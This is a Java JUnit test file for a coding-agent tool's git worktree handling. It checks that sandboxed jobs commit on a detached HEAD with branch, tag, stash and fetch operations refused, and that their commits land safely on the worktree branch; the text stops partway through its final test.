package org.codezaiku.run;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.node.ObjectNode;
import org.codezaiku.Config;
import org.codezaiku.exec.GitDirGuard;
import org.codezaiku.exec.GitOutside;
import org.codezaiku.exec.GitRemotes;
import org.codezaiku.exec.Sandbox;
import org.codezaiku.mcp.McpJobs;
import org.codezaiku.testsupport.RecordingModel;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Assumptions;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFilePermissions;
import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;

import static org.codezaiku.run.RunNoCommitTest.ADD;
import static org.codezaiku.run.RunNoCommitTest.git;
import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * The owner's decision ("Do A"): a job that may commit, whose workspace is a linked worktree, under this machine's sandbox, commits on a
 * detached HEAD with the repository's refs closed to its commands, and its commits go on the worktree's branch at its end, by a
 * compare-and-set, or the document says why not. With real git and this machine's real sandbox; the stand-in model runs the commands.
 */
class WorktreeBranchTest {

    @TempDir Path tmp;
    String realHome;
    Path main, wt;

    @BeforeEach void home() throws Exception { realHome = RunPins.homeAt(tmp.resolve("home")); }

    @AfterEach void back() {
        WorktreeBranch.beforeTheMoveForTests = null;
        for (Process p : started) stop(p);
        GitDirGuard.forgetForTests();   // the guard a job's start began here (Sandbox.model) stops looking: no helper of it runs in a later test
        Sandbox.forTests(null);
        Sandbox.loginForTests(null);
        GitRemotes.personForTests(null);
        GitRemotes.forgetForTests();
        GitOutside.forgetForTests();
        RunPins.homeBack(realHome);
    }

    /** Every process a test starts, ended by its id when the test ends. */
    final List<Process> started = new ArrayList<>();

    /** This machine's sandbox, as a job has it (the suite runs with it off). */
    static void sandboxOn() {
        Sandbox.Found real = Sandbox.probe();
        Assumptions.assumeTrue(real.on(), "skipped: no sandbox on this machine (" + real.why() + ")");
        Sandbox.forTests(real);
        Map<String, String> login = new LinkedHashMap<>();
        login.put("PATH", "/usr/local/bin:/usr/bin:/bin");
        login.put("LANG", "C.UTF-8");
        Sandbox.loginForTests(login);
    }

    /** A repository on main with one commit, and a linked worktree of it on branch work: the workspace. */
    void worktree() throws Exception {
        main = RunNoCommitTest.repo(tmp.resolve("main"), "main");
        git(main, "worktree", "add", "-q", "-b", "work", tmp.resolve("wt").toString());
        wt = tmp.resolve("wt");
    }

    /** A model that runs each command in turn, one a turn, then finishes; {@code meanwhile} is called before each command is sent. */
    static RecordingModel script(Consumer<Integer> meanwhile, String... commands) throws Exception {
        return new RecordingModel(req -> {
            int done = shells(req);
            if (meanwhile != null) meanwhile.accept(done);
            if (done < commands.length) return RecordingModel.calls("shell", RecordingModel.J.createObjectNode().put("command", commands[done]));
            return RecordingModel.calls("task_done", "{\"summary\":\"done\"}");
        });
    }

    static RecordingModel script(String... commands) throws Exception { return script(null, commands); }

    static int shells(JsonNode req) {
        int n = 0;
        for (JsonNode m : req.path("messages")) for (JsonNode c : m.path("tool_calls")) if ("shell".equals(c.path("function").path("name").asText())) n++;
        return n;
    }

    /** What the job's commands printed, every tool result of the last request, in order. */
    static String printed(RecordingModel m) {
        StringBuilder sb = new StringBuilder();
        List<JsonNode> rs = m.requests();
        for (JsonNode msg : rs.get(rs.size() - 1).path("messages")) if ("tool".equals(msg.path("role").asText())) sb.append(msg.path("content").asText()).append('\n');
        return sb.toString();
    }

    RunPins.Ran run(RecordingModel m, String... more) throws Exception {
        List<String> a = new ArrayList<>(List.of("--drive", m.url(), "--model", "stand-in"));
        a.addAll(List.of(more));
        return RunPins.run(wt, "Add add(a, b) to calc.py.", a.toArray(new String[0]));
    }

    static final String KICKOFF = "This job works in a git worktree on a detached HEAD at the commit branch work is at: commit as usual, and when the job "
            + "ends your commits are put on work. A commit there also prints git's \"Unable to create '…/packed-refs.lock'\" and is made all the "
            + "same. Making or moving branches and tags, stashing and fetching are closed to this job; whoever gave the task can open them with "
            + "--open-refs.";

    @Test void aJobInAWorktreeCommitsOnADetachedHeadAndItsCommitGoesOnTheBranch() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD"), mainAt = git(main, "rev-parse", "HEAD");
        String[] during = new String[2];
        try (RecordingModel m = script(i -> { if (i == 0) { try { during[0] = git(wt, "rev-parse", "--abbrev-ref", "HEAD"); during[1] = git(wt, "rev-parse", "HEAD"); }
                                                          catch (Exception e) { throw new IllegalStateException(e); } } },
                ADD + " && git commit -qam 'add add'; echo rc=$?; git log --oneline -1")) {
            RunPins.Ran r = run(m);
            assertTrue(RecordingModel.userText(m.requests().get(0)).contains(KICKOFF), "the model is told where it is: " + RecordingModel.userText(m.requests().get(0)));
            assertEquals("HEAD", during[0], "during the job HEAD is detached");
            assertEquals(start, during[1], "at the commit the branch was at");
            assertTrue(printed(m).contains("rc=0"), "the job's commit was made: " + printed(m));
            String now = git(wt, "rev-parse", "refs/heads/work");
            assertNotEquals(start, now);
            assertEquals(start, git(wt, "rev-parse", now + "^"), "the job's commit sits on what the branch was");
            assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"), "HEAD is on the branch again");
            assertEquals(mainAt, git(main, "rev-parse", "HEAD"), "main where it was");
            assertEquals("", git(wt, "status", "--porcelain"), "nothing left over");
            assertEquals("add add", git(wt, "log", "-1", "--format=%s"));
            JsonNode d = r.doc().path("worktreeBranch");
            System.out.println("worktreeBranch: " + d.toPrettyString());
            assertEquals("refs/heads/work", d.path("branch").asText(), d.toString());
            assertEquals(start, d.path("began").asText());
            assertEquals(now, d.path("head").asText());
            assertEquals("[\"" + now + "\"]", d.path("commits").toString());
            assertTrue(d.path("moved").asBoolean(false) && d.path("onBranch").asBoolean(false) && d.path("finished").asBoolean(false), d.toString());
            assertTrue(d.path("refsClosed").asText().startsWith("the repository's branches, tags and stash were closed to the job's commands"), d.toString());
            assertEquals(0, d.path("movedBySomeoneElse").size());
            assertFalse(d.has("why"));
            // the reflog says what CodeZaiku did, in words a person reads
            String headLog = git(wt, "reflog", "-n", "4", "--format=%gs", "HEAD"), branchLog = git(wt, "reflog", "-n", "2", "--format=%gs", "refs/heads/work");
            assertTrue(headLog.contains("codezaiku run: HEAD back on work at the job's end"), headLog);
            assertTrue(headLog.contains("codezaiku run: HEAD detached at work's commit for the job; its commits go on work at its end"), headLog);
            assertTrue(branchLog.startsWith("codezaiku run: the job's commits put on work"), branchLog);
            assertFalse(Files.exists(WorktreeBranch.recordOf(wt)), "the record of the start is gone once the end has run");
        }
    }

    /** The record of a job's start lies in CodeZaiku's home, owner-only, where no command of a job can write. */
    @Test void theRecordOfTheStartLiesWhereNoCommandOfAJobCanWrite() throws Exception {
        sandboxOn();
        worktree();
        Path record = WorktreeBranch.recordOf(wt);
        assertEquals(tmp.resolve("home/.codezaiku/worktree-branch").toRealPath(), record.getParent().toRealPath());
        assertEquals("rwx------", PosixFilePermissions.toString(Files.getPosixFilePermissions(record.getParent())));
        for (Path w : Sandbox.writableBy(wt)) assertFalse(record.toAbsolutePath().normalize().startsWith(w), "a job's command can write " + w);
        assertNotEquals(List.of(), Sandbox.writableBy(wt));
    }

    @Test void severalCommitsAnAmendAndARebaseOfItsOwnGoOnTheBranch() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(
                ADD + " && git commit -qam one && echo x > notes.txt && git add notes.txt && git commit -qm two; echo rc=$?",
                "echo y >> notes.txt && git commit -qa --amend -m 'two, amended'; echo rc=$?",
                "GIT_SEQUENCE_EDITOR=\"sed -i -e '2s/^pick/squash/'\" GIT_EDITOR=true git rebase -q -i HEAD~2; echo rc=$?")) {
            RunPins.Ran r = run(m);
            assertFalse(printed(m).contains("rc=1") || printed(m).contains("rc=128"), "every one done: " + printed(m));
            String now = git(wt, "rev-parse", "refs/heads/work");
            assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
            assertEquals(start, git(wt, "rev-parse", now + "^"), "one squashed commit on what the branch was: " + git(wt, "log", "--oneline", "-3"));
            assertEquals("", git(wt, "status", "--porcelain"));
            assertTrue(Files.readString(wt.resolve("notes.txt")).contains("y"));
            JsonNode d = r.doc().path("worktreeBranch");
            assertTrue(d.path("moved").asBoolean(false), d.toString());
            assertEquals(1, d.path("commits").size(), d.toString());
        }
    }

    @Test void makingOrMovingABranchATagOrAStashIsRefusedByGitAndTheJobGoesOn() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD"), mainAt = git(main, "rev-parse", "HEAD");
        try (RecordingModel m = script(
                "git branch feature; echo rc=$?",
                "git tag v1; echo rc=$?",
                "echo changed >> calc.py && git stash; echo rc=$?; git status --porcelain",
                "git checkout -b other; echo rc=$?",
                "git branch -f main HEAD; echo rc=$?",
                "git commit -qam 'the work'; echo rc=$?")) {
            RunPins.Ran r = run(m);
            String out = printed(m);
            System.out.println("what git said in the job:\n" + out);
            List<String> rcs = new ArrayList<>();
            for (String l : out.split("\n")) if (l.startsWith("rc=")) rcs.add(l);
            assertEquals(6, rcs.size(), out);
            for (int i = 0; i < 5; i++) assertNotEquals("rc=0", rcs.get(i), "refused by git: command " + (i + 1) + ": " + out);
            assertEquals("rc=0", rcs.get(5), "the job went on and committed: " + out);
            assertTrue(out.contains(" M calc.py"), "a refused stash leaves the change in the working tree: " + out);
            String refs = git(wt, "for-each-ref", "--format=%(refname)");
            for (String gone : List.of("refs/heads/feature", "refs/heads/other", "refs/tags/v1", "refs/stash")) assertFalse(refs.contains(gone), gone + ": " + refs);
            assertEquals(mainAt, git(main, "rev-parse", "refs/heads/main"), "main where it was");
            String now = git(wt, "rev-parse", "refs/heads/work");
            assertEquals(start, git(wt, "rev-parse", now + "^"), "the work was committed and put on work");
            assertTrue(git(wt, "show", "HEAD").contains("changed"), "nothing of the work lost");
            assertTrue(r.doc().path("worktreeBranch").path("moved").asBoolean(false), r.doc().path("worktreeBranch").toString());
        }
    }

    @Test void theMainCheckoutsBranchMovedBySomeoneElseIsListedAndLeft() throws Exception {
        sandboxOn();
        worktree();
        String mainStart = git(main, "rev-parse", "HEAD"), start = git(wt, "rev-parse", "HEAD");
        String[] moved = new String[1];
        try (RecordingModel m = script(i -> {
            if (i != 0) return;
            try {   // the person commits in the main checkout while the job runs
                Files.writeString(main.resolve("notes.txt"), "the person's own work\n");
                git(main, "add", "notes.txt");
                git(main, "commit", "-q", "-m", "the person's commit");
                moved[0] = git(main, "rev-parse", "HEAD");
            } catch (Exception e) { throw new IllegalStateException(e); }
        }, ADD + " && git commit -qam add")) {
            RunPins.Ran r = run(m);
            assertEquals(moved[0], git(main, "rev-parse", "refs/heads/main"), "the person's commit is where they put it");
            JsonNode d = r.doc().path("worktreeBranch");
            JsonNode listed = RunNoCommitTest.entry(d.path("movedBySomeoneElse"), "refs/heads/main");
            assertTrue(listed != null && mainStart.equals(listed.path("from").asText()) && moved[0].equals(listed.path("to").asText()), d.toString());
            assertTrue(d.path("moved").asBoolean(false), "the job's own branch moved all the same: " + d);
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"));
        }
    }

    @Test void theWorktreesBranchMovedBySomeoneElseIsNotOverwritten() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        String[] theirs = new String[1];
        try (RecordingModel m = script(i -> {
            if (i != 1) return;
            try {   // someone else moves work, from the main checkout, after the job's commit
                git(main, "checkout", "-q", "-b", "elsewhere");
                Files.writeString(main.resolve("theirs.txt"), "theirs\n");
                git(main, "add", "theirs.txt");
                git(main, "commit", "-q", "-m", "their commit");
                theirs[0] = git(main, "rev-parse", "HEAD");
                git(main, "update-ref", "refs/heads/work", theirs[0]);
            } catch (Exception e) { throw new IllegalStateException(e); }
        }, ADD + " && git commit -qam add", "true")) {
            RunPins.Ran r = run(m);
            assertEquals(theirs[0], git(wt, "rev-parse", "refs/heads/work"), "their move stands");
            String head = git(wt, "rev-parse", "HEAD");
            assertEquals(start, git(wt, "rev-parse", head + "^"), "the job's work is at HEAD");
            assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"), "HEAD stays where the job left it, detached");
            JsonNode d = r.doc().path("worktreeBranch");
            assertFalse(d.path("moved").asBoolean(true), d.toString());
            assertEquals("work is no longer where it was: someone else moved it to " + theirs[0] + " while the job ran", d.path("why").asText());
            assertEquals("The job's work is at " + head + ". git -C " + wt.toAbsolutePath().normalize() + " switch work && git -C " + wt.toAbsolutePath().normalize()
                    + " cherry-pick " + start + ".." + head + " puts the job's commits on top of what is on work now", d.path("byHand").asText());
            assertEquals(head, d.path("head").asText());
        }
    }

    /** While the job's HEAD is detached the branch is checked out nowhere, and someone checks it out in another worktree: it is not moved under them. */
    @Test void theBranchCheckedOutElsewhereMeanwhileIsNotMoved() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(i -> {
            if (i != 1) return;
            try { git(main, "checkout", "-q", "work"); } catch (Exception e) { throw new IllegalStateException(e); }   // the main checkout takes work
        }, ADD + " && git commit -qam add", "true")) {
            RunPins.Ran r = run(m);
            assertEquals(start, git(main, "rev-parse", "refs/heads/work"), "not moved under the checkout that has it");
            JsonNode d = r.doc().path("worktreeBranch");
            assertFalse(d.path("moved").asBoolean(true), d.toString());
            assertEquals("work is checked out in the worktree at " + main.toRealPath() + " now", d.path("why").asText(), d.toString());
            assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"));
        }
    }

    @Test void aJobThatAmendsTheCommitItBeganOnLeavesTheBranchWhereItWas() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(ADD + " && git commit -qa --amend -m 'start, amended'; echo rc=$?")) {
            RunPins.Ran r = run(m);
            assertTrue(printed(m).contains("rc=0"), printed(m));
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work"), "the branch is where it was");
            JsonNode d = r.doc().path("worktreeBranch");
            assertFalse(d.path("moved").asBoolean(true), d.toString());
            assertEquals("the job's HEAD does not descend from the commit it began on: the job rewrote that commit", d.path("why").asText());
            assertTrue(d.path("byHand").asText().endsWith("switch -C work puts work at the job's history, in place of the commit it began on, if work is still at "
                    + start), d.toString());
            assertEquals("start, amended", git(wt, "log", "-1", "--format=%s", "HEAD"), "HEAD stays where the job left it");
        }
    }

    @Test void aRebaseLeftHalfDoneLeavesTheBranchWhereItWas() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(ADD + " && git commit -qam one && echo x > n.txt && git add n.txt && git commit -qm two",
                "GIT_SEQUENCE_EDITOR=\"sed -i -e 's/^pick/edit/'\" git rebase -q -i HEAD~2; echo rc=$?")) {
            RunPins.Ran r = run(m);
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work"), "the branch is where it was");
            JsonNode d = r.doc().path("worktreeBranch");
            assertFalse(d.path("moved").asBoolean(true), d.toString());
            assertEquals("a rebase the job began is still in progress", d.path("why").asText(), d.toString());
            assertTrue(d.path("byHand").asText().contains("status says where it stands"), d.toString());
        }
    }

    @Test void aFollowUpCommitsOnADetachedHeadToo() throws Exception {
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script(ADD + " && git commit -qam one")) {
            RunPins.Ran one = run(m, "--keep", "--task-id", "wt-1");
            assertTrue(one.doc().path("worktreeBranch").path("moved").asBoolean(false), one.doc().toString());
        }
        String afterOne = git(wt, "rev-parse", "refs/heads/work");
        try (RecordingModel m = new RecordingModel(req -> {   // the earlier round's calls are in the conversation: count those after the follow-up
            int after = 0;
            boolean seen = false;
            for (JsonNode msg : req.path("messages")) {
                if ("user".equals(msg.path("role").asText()) && msg.path("content").asText("").contains("FOLLOW-UP")) { seen = true; after = 0; }
                if (seen) for (JsonNode c : msg.path("tool_calls")) if ("shell".equals(c.path("function").path("name").asText())) after++;
            }
            return after == 0 ? RecordingModel.calls("shell", RecordingModel.J.createObjectNode().put("command", "echo more >> calc.py && git commit -qam two"))
                    : RecordingModel.calls("task_done", "{\"summary\":\"done\"}");
        })) {
            RunPins.Ran two = run(m, "--continue", "wt-1");
            String follow = RecordingModel.userText(m.requests().get(0));
            assertTrue(follow.contains(KICKOFF), "said again on the follow-up: " + follow);
            JsonNode d = two.doc().path("worktreeBranch");
            assertTrue(d.path("moved").asBoolean(false), d.toString());
            assertEquals(afterOne, d.path("began").asText());
        }
        assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
        assertEquals(start, git(wt, "rev-parse", "refs/heads/work~2"), "two commits on what the branch was: " + git(wt, "log", "--oneline", "-3"));
    }

    @Test void theOptionThatOpensTheRefsIsTodaysBehaviour() throws Exception {
        sandboxOn();
        for (boolean bySetting : List.of(false, true)) {
            Path base = Files.createDirectories(tmp.resolve(bySetting ? "by-setting" : "by-option"));
            main = RunNoCommitTest.repo(base.resolve("main"), "main");
            git(main, "worktree", "add", "-q", "-b", "work", base.resolve("wt").toString());
            wt = base.resolve("wt");
            String start = git(wt, "rev-parse", "HEAD");
            if (bySetting) Config.set(WorktreeBranch.SETTING, "on");
            try (RecordingModel m = script("git branch feature; echo rc=$?; " + ADD + " && git commit -qam add; echo rc=$?")) {
                RunPins.Ran r = bySetting ? run(m) : run(m, "--open-refs");
                assertFalse(r.doc().has("worktreeBranch"), "no field: as before: " + r.doc());
                assertFalse(RecordingModel.userText(m.requests().get(0)).contains("detached HEAD"));
                assertFalse(printed(m).contains("rc=128"), printed(m));
                assertTrue(git(wt, "for-each-ref", "--format=%(refname)").contains("refs/heads/feature"), "a branch the job makes is made");
                assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
                assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"), "the commit went on the branch as it always did");
                assertFalse(git(wt, "reflog", "-n", "3", "--format=%gs", "HEAD").contains("codezaiku"), "HEAD was never detached");
            } finally { if (bySetting) Config.unset(WorktreeBranch.SETTING); }
        }
    }

    @Test void aPlainRepositoryIsAsBeforeAndSaysNothing() throws Exception {
        sandboxOn();
        Path ws = RunNoCommitTest.repo(tmp.resolve("plain"), "work");
        wt = ws;
        String start = git(ws, "rev-parse", "HEAD");
        try (RecordingModel m = script(ADD + " && git commit -qam add")) {
            RunPins.Ran r = run(m);
            assertFalse(r.doc().has("worktreeBranch"), r.doc().toString());
            assertEquals(start, git(ws, "rev-parse", "refs/heads/work^"));
            assertEquals("refs/heads/work", git(ws, "symbolic-ref", "HEAD"));
        }
    }

    @Test void withNoSandboxAWorktreeIsAsBeforeAndTheDocumentSaysSo() throws Exception {
        Sandbox.forTests(new Sandbox.Found(Sandbox.Kind.NONE, "none here", 0, false, null));
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script("git branch feature; " + ADD + " && git commit -qam add")) {
            RunPins.Ran r = run(m);
            JsonNode d = r.doc().path("worktreeBranch");
            assertEquals("the job's commands were not kept from the repository's other branches: this machine runs them without a sandbox (none here)",
                    d.path("note").asText(), d.toString());
            assertFalse(d.has("refsClosed"));
            assertTrue(git(wt, "for-each-ref", "--format=%(refname)").contains("refs/heads/feature"), "as before: nothing kept it");
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"), "the commit went on the branch directly");
            assertFalse(RecordingModel.userText(m.requests().get(0)).contains("detached HEAD"));
        }
    }

    @Test void aWorktreeDetachedBeforeTheJobIsLeftAsItIs() throws Exception {
        sandboxOn();
        worktree();
        git(wt, "checkout", "-q", "--detach");
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script("git branch feature; echo rc=$?; " + ADD + " && git commit -qam add")) {
            RunPins.Ran r = run(m);
            assertTrue(RecordingModel.userText(m.requests().get(0)).contains("This job works in a git worktree on a detached HEAD: commit as usual, and your "
                    + "commits stay at HEAD."), RecordingModel.userText(m.requests().get(0)));
            assertTrue(printed(m).contains("rc=128"), "the refs were closed all the same: " + printed(m));
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work"), "no branch moved");
            assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"), "left detached, as it was");
            String head = git(wt, "rev-parse", "HEAD");
            assertEquals(start, git(wt, "rev-parse", head + "^"), "the job's commit is at HEAD");
            JsonNode d = r.doc().path("worktreeBranch");
            assertTrue(d.path("branch").isNull(), d.toString());
            assertEquals("HEAD was detached when the job began, so no branch was moved: the job's commits are at HEAD", d.path("note").asText());
            assertEquals("[\"" + head + "\"]", d.path("commits").toString());
        }
    }

    @Test void aWorktreeWhoseBranchHasNoCommitIsAsBefore() throws Exception {
        sandboxOn();
        main = RunNoCommitTest.repo(tmp.resolve("main"), "main");
        git(main, "worktree", "add", "-q", "--orphan", "-b", "fresh", tmp.resolve("wt").toString());
        wt = tmp.resolve("wt");
        try (RecordingModel m = script(ADD.replace(">>", ">") + " && git add calc.py && git commit -qm first; echo rc=$?")) {
            RunPins.Ran r = run(m);
            JsonNode d = r.doc().path("worktreeBranch");
            assertEquals("the job's commands were not kept from the repository's other branches: the branch the worktree is on has no commit yet, so "
                    + "there is no commit to work from on a detached HEAD", d.path("note").asText(), d.toString());
            assertTrue(printed(m).contains("rc=0"), printed(m));
            assertEquals("first", git(wt, "log", "-1", "--format=%s", "refs/heads/fresh"), "the first commit made the branch, as before");
        }
    }

    /** The index's bytes, a staged change, an unstaged change and an untracked file are as they were, across the start and across the end. */
    @Test void theIndexAndTheWorkingTreeAreAsTheyWereAcrossTheStartAndTheEnd() throws Exception {
        sandboxOn();
        worktree();
        Files.writeString(wt.resolve("staged.txt"), "staged\n");
        git(wt, "add", "staged.txt");
        Files.writeString(wt.resolve("calc.py"), Files.readString(wt.resolve("calc.py")) + "# unstaged\n");
        Files.writeString(wt.resolve("untracked.txt"), "untracked\n");
        Path index = Path.of(git(wt, "rev-parse", "--absolute-git-dir")).resolve("index");
        byte[] before = Files.readAllBytes(index);
        String status = git(wt, "status", "--porcelain");
        byte[][] during = new byte[1][];
        String[] statusDuring = new String[1], headDuring = new String[1];
        try (RecordingModel m = script(i -> {
            if (i != 0) return;
            try { during[0] = Files.readAllBytes(index); statusDuring[0] = git(wt, "status", "--porcelain"); headDuring[0] = git(wt, "rev-parse", "--abbrev-ref", "HEAD"); }
            catch (Exception e) { throw new IllegalStateException(e); }
        }, "true")) {
            RunPins.Ran r = run(m);
            assertEquals("HEAD", headDuring[0], "detached during the job");
            assertArrayEquals(before, during[0], "the index's bytes across the start");
            assertEquals(status, statusDuring[0], "staged, unstaged and untracked across the start");
            assertArrayEquals(before, Files.readAllBytes(index), "the index's bytes across the end");
            assertEquals(status, git(wt, "status", "--porcelain"), "staged, unstaged and untracked across the end");
            assertTrue(status.contains("A  staged.txt") && status.contains("M calc.py") && status.contains("?? untracked.txt"), status);
            assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
            JsonNode d = r.doc().path("worktreeBranch");
            assertFalse(d.path("moved").asBoolean(true), d.toString());
            assertTrue(d.path("onBranch").asBoolean(false), d.toString());
            assertEquals(0, d.path("commits").size());
        }
    }

    /**
     * With the refs closed, fetching and pulling cannot update the remote-tracking refs: what git says, that the job goes on and nothing of
     * its work is lost. The remote is a repository inside the worktree (ignored), which the job's commands can read.
     */
    @Test void fetchingAndPullingAreClosedAndTheJobGoesOn() throws Exception {
        sandboxOn();
        worktree();
        Path remote = wt.resolve(".remote.git");
        git(tmp, "init", "-q", "--bare", "-b", "main", remote.toString());   // the branch named: a machine's git may call a new repository's branch otherwise
        Files.writeString(main.resolve(".git/info/exclude"), ".remote.git/\n", StandardCharsets.UTF_8);
        git(main, "remote", "add", "origin", remote.toString());
        git(main, "push", "-q", "origin", "main");
        git(main, "fetch", "-q", "origin");
        Path other = tmp.resolve("other");
        git(tmp, "clone", "-q", remote.toString(), other.toString());
        git(other, "config", "user.name", "t");
        git(other, "config", "user.email", "t@example.test");
        Files.writeString(other.resolve("theirs.txt"), "theirs\n");
        git(other, "add", "theirs.txt");
        git(other, "commit", "-q", "-m", "on the remote");
        git(other, "push", "-q", "origin", "main");
        String tracking = git(main, "rev-parse", "refs/remotes/origin/main"), start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = script("git fetch origin; echo rc=$?", "git pull --ff-only origin main; echo rc=$?", ADD + " && git commit -qam add; echo rc=$?")) {
            RunPins.Ran r = run(m);
            String out = printed(m);
            System.out.println("fetch and pull in the job:\n" + out);
            List<String> rcs = new ArrayList<>();
            for (String l : out.split("\n")) if (l.startsWith("rc=")) rcs.add(l);
            assertEquals(3, rcs.size(), out);
            assertNotEquals("rc=0", rcs.get(0), "git fetch: " + out);
            assertNotEquals("rc=0", rcs.get(1), "git pull: " + out);
            assertEquals("rc=0", rcs.get(2), "the job went on: " + out);
            assertTrue(out.contains("refs/remotes/origin/main"), "git names the ref it could not write: " + out);
            assertEquals(tracking, git(main, "rev-parse", "refs/remotes/origin/main"), "the remote-tracking ref where it was");
            assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"), "the job's commit is on work");
            assertFalse(Files.exists(wt.resolve("theirs.txt")), "nothing of the remote was merged in");
            assertTrue(r.doc().path("worktreeBranch").path("moved").asBoolean(false), r.doc().path("worktreeBranch").toString());
        }
    }

    // ── as programs of their own: a kill, an end that never ran, and the code verb ───────────────────────────────────────────

    /** The program as a host starts it, in {@code dir}, with this test's home and this machine's sandbox (the suite's setting taken off). */
    Process child(Path dir, Path stderr, String... args) throws Exception {
        List<String> cmd = new ArrayList<>(List.of(Path.of(System.getProperty("java.home"), "bin", "java").toString(),
                "-Duser.home=" + tmp.resolve("home"), "-Dcodezaiku.openrouter.lists=off", "-Dcodezaiku.github.api=http://127.0.0.1:9",
                "-Dcodezaiku.sys=" + System.getProperty("codezaiku.sys"), "-Dcodezaiku.dev=" + System.getProperty("codezaiku.dev"),
                "-cp", System.getProperty("java.class.path"), "org.codezaiku.FamiliarMain"));
        cmd.addAll(List.of(args));
        ProcessBuilder pb = new ProcessBuilder(cmd).directory(dir.toFile()).redirectError(stderr.toFile());
        pb.environment().put("CODEZAIKU_UPDATE", "off");
        pb.environment().remove("CODEZAIKU_SANDBOX");   // this machine's sandbox, as a job has it
        return pb.start();
    }

    static void stop(Process p) {
        p.descendants().forEach(ProcessHandle::destroyForcibly);
        p.destroyForcibly();
    }

    /** A model that commits on its first turn and holds its answer on the second: the job is at work when the test ends it. */
    static RecordingModel commitsThenHolds() throws Exception {
        return new RecordingModel(req -> shells(req) == 0
                ? RecordingModel.calls("shell", RecordingModel.J.createObjectNode().put("command", ADD + " && git commit -qam add"))
                : null);
    }

    @Test void aKillAfterACommitStillPutsItOnTheBranch() throws Exception {
        Assumptions.assumeFalse(System.getProperty("os.name", "").toLowerCase(Locale.ROOT).contains("win"), "the signal is sent with kill");
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        try (RecordingModel m = commitsThenHolds()) {
            Process p = child(wt, tmp.resolve("kill.err"), "run", "--text", "Add add(a, b).", "--output-format", "json", "--no-session", "-q",
                    "--drive", m.url(), "--model", "stand-in");
            try {
                long until = System.currentTimeMillis() + 90_000;
                while (m.requests().size() < 2 && System.currentTimeMillis() < until && p.isAlive()) Thread.sleep(100);
                assertEquals(2, m.requests().size(), "the job committed and the model is answering again: " + Files.readString(tmp.resolve("kill.err")));
                assertEquals("HEAD", git(wt, "rev-parse", "--abbrev-ref", "HEAD"), "detached while the job runs");
                long t0 = System.currentTimeMillis();
                assertEquals(0, new ProcessBuilder("kill", "-TERM", String.valueOf(p.pid())).start().waitFor());
                assertTrue(p.waitFor(60, TimeUnit.SECONDS));
                long took = System.currentTimeMillis() - t0;
                System.out.println("a kill after a commit: " + took + " ms from SIGTERM to the program's end");
                assertTrue(took < RunVerb.killBudgetMs() + RunKillTest.MARGIN_MS, took + " ms");
                List<JsonNode> docs = RunKillTest.documents(p);
                assertEquals(1, docs.size());
                JsonNode d = docs.get(0).path("worktreeBranch");
                assertTrue(docs.get(0).path("interrupted").asBoolean(false));
                assertTrue(d.path("moved").asBoolean(false) && d.path("finished").asBoolean(false), d.toString());
                assertEquals("refs/heads/work", git(wt, "symbolic-ref", "HEAD"));
                assertEquals(start, git(wt, "rev-parse", "refs/heads/work^"), "the job's commit went on the branch on the kill path");
                assertFalse(Files.exists(WorktreeBranch.recordOf(wt)), "the end ran: no record left");
            } finally { stop(p); }
        }
    }

    /**
     * A job killed outright after a commit: its end never ran, the worktree is on a detached HEAD at its commit and the branch where it
     * was, and its record says so. The next job here does the end's step for it first, under the same rules, and says so.
     */
    @Test void aJobWhoseEndNeverRanIsSettledByTheNextJob() throws Exception {
        Assumptions.assumeFalse(System.getProperty("os.name", "").toLowerCase(Locale.ROOT).contains("win"), "the signal is sent with kill");
        sandboxOn();
        worktree();
        String start = git(wt, "rev-parse", "HEAD");
        String made;
        try (RecordingModel m = commitsThenHolds()) {
